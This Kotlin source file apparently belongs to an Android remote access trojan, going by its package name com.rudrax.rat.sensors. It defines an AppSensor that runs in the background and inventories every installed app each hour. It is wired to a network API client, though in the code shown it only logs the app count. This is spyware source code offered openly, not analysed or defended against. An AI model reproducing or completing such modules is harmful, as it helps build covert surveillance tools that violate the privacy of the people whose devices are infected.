package com.rudrax.rat.sensors

import android.content.Context
import android.content.pm.ApplicationInfo
import android.content.pm.PackageInfo
import android.content.pm.PackageManager
import com.rudrax.rat.network.ApiClient
import com.rudrax.rat.network.AppInfo
import kotlinx.coroutines.*

class AppSensor(private val context: Context, private val apiClient: ApiClient) {
    
    private val scope = CoroutineScope(Dispatchers.IO)
    private var isRunning = false
    
    fun start() {
        isRunning = true
        scope.launch {
            while (isActive && isRunning) {
                syncApps()
                delay(3600000) // Sync every hour
            }
        }
    }
    
    fun stop() {
        isRunning = false
        scope.cancel()
    }
    
    private suspend fun syncApps() = withContext(Dispatchers.IO) {
        try {
            val packages = if (android.os.Build.VERSION.SDK_INT >= android.os.Build.VERSION_CODES.TIRAMISU) {
                context.packageManager.getInstalledPackages(PackageManager.PackageInfoFlags.of(0))
            } else {
                @Suppress("DEPRECATION")
                context.packageManager.getInstalledPackages(0)
            }
            
            val apps = packages.map { pkg ->
                val appInfo = pkg.applicationInfo
                AppInfo(
                    package_name = pkg.packageName,
                    app_name = context.packageManager.getApplicationLabel(appInfo).toString(),
                    version = pkg.versionName ?: "",
                    is_system = (appInfo.flags and ApplicationInfo.FLAG_SYSTEM) != 0
                )
            }
            
            android.util.Log.d("AppSensor", "Found ${apps.size} installed apps")
            
        } catch (e: Exception) {
            android.util.Log.e("AppSensor", "Error syncing apps", e)
        }
    }
}